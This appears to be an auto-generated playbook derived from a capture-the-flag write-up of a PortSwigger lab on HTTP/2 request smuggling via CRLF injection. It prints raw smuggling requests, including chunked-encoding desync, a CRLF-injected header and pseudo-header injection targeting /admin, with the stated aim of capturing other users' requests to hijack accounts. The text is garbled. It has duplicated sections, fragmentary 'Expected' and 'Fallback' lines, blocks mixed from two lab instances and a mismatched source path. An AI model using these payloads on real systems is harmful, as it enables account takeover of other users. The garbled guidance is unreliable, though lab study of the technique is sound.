# HTTP/2 request smuggling via CRLF injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE174A90A100285A`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-13/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-13/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP/2 request smuggling via CRLF injection! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP/2 request smuggling via CRLF injection! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for HTTP/2 request smuggling via CRLF injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Login page: In here, the web application has a login page. That being said, if we can capture other user's requests, we could potentially takeover their account. To do so, we can try to do HTTP request smuggling. First, test the web application accept HTTP/2 (HTTP version 2) or not: To send HTTP/2 requests using Burp Repeater, you need to enable the Allow HTTP/2 ALPN override option and manually change the protocol to HTTP/2 using the Inspector. As you can see, it accepts HTTP/2. Now,

Documented artifact:
POST / HTTP/2
Host: 0a5e001603e9ba1cc0630ad000180094.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

GET /404pls HTTP/1.1
Host: 0a5e001603e9ba1cc0630ad000180094.web-security-academy.net
Content-Length: 25

smuggled=yes

**Expected:** Return \r, Line Feed \n) injection? Even if websites take steps to prevent basic H2.

**Fallback:** when we send the request, nothing happen.

### exploitation: Exploitation (command 2)

Home page: Login page: In here, the web application has a login page. That being said, if we can capture other user's requests, we could potentially takeover their account. To do so, we can try to do HTTP request smuggling. First, test the web application accept HTTP/2 (HTTP version 2) or not: To send HTTP/2 requests using Burp Repeater, you need to enable the Allow HTTP/2 ALPN override option and manually change the protocol to HTTP/2 using the Inspector. As you can see, it accepts HTTP/2. Now,

Documented artifact:
POST / HTTP/2
Host: 0a5e001603e9ba1cc0630ad000180094.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X:Foo: x

**Expected:** Return \r, Line Feed \n) injection? Even if websites take steps to prevent basic H2.

**Fallback:** when we send the request, nothing happen.

### exploitation: Exploitation (command 3)

Home page: Login page: In here, the web application has a login page. That being said, if we can capture other user's requests, we could potentially takeover their account. To do so, we can try to do HTTP request smuggling. First, test the web application accept HTTP/2 (HTTP version 2) or not: To send HTTP/2 requests using Burp Repeater, you need to enable the Allow HTTP/2 ALPN override option and manually change the protocol to HTTP/2 using the Inspector. As you can see, it accepts HTTP/2. Now,

Documented artifact:
Foo: bar\nTransfer-Encoding: chunked

**Expected:** Return \r, Line Feed \n) injection? Even if websites take steps to prevent basic H2.

**Fallback:** when we send the request, nothing happen.

### exploitation: Exploitation

Home page: Login page: In here, we see the web application has a login page. If we can capture some users' requests, we could hijack their accont! To do so, we can try to exploit HTTP request smuggling vulnerability. Now, we can try to send a HTTP/2 (HTTP version 2) request: Note: To send HTTP/2 requests using Burp Repeater, you need to enable the Allow HTTP/2 ALPN override option and manually change the protocol to HTTP/2 using the Inspector. As you can see, the web application accepts HTTP/2.

Documented artifact:
POST / HTTP/2
Host: 0a260048048eb6b8c19b638500330014.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

GET /404pls HTTP/1.1
Host: 0a260048048eb6b8c19b638500330014.web-security-academy.net
Content-Length: 25

smuggled=yes

**Expected:** we see the web application has a login page.

### exploitation: Exploitation (command 2)

Home page: Login page: In here, we see the web application has a login page. If we can capture some users' requests, we could hijack their accont! To do so, we can try to exploit HTTP request smuggling vulnerability. Now, we can try to send a HTTP/2 (HTTP version 2) request: Note: To send HTTP/2 requests using Burp Repeater, you need to enable the Allow HTTP/2 ALPN override option and manually change the protocol to HTTP/2 using the Inspector. As you can see, the web application accepts HTTP/2.

Documented artifact:
POST / HTTP/2
Host: 0a260048048eb6b8c19b638500330014.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X-Foo: x

**Expected:** we see the web application has a login page.

### exploitation: Exploitation (command 3)

Home page: Login page: In here, we see the web application has a login page. If we can capture some users' requests, we could hijack their accont! To do so, we can try to exploit HTTP request smuggling vulnerability. Now, we can try to send a HTTP/2 (HTTP version 2) request: Note: To send HTTP/2 requests using Burp Repeater, you need to enable the Allow HTTP/2 ALPN override option and manually change the protocol to HTTP/2 using the Inspector. As you can see, the web application accepts HTTP/2.

Documented artifact:
:method GET
:path /
:authority vulnerable-website.com
foo bar\r\n
\r\n
GET /admin HTTP/1.1\r\n
Host: vulnerable-website.com

**Expected:** we see the web application has a login page.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-13/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-13/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-14/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
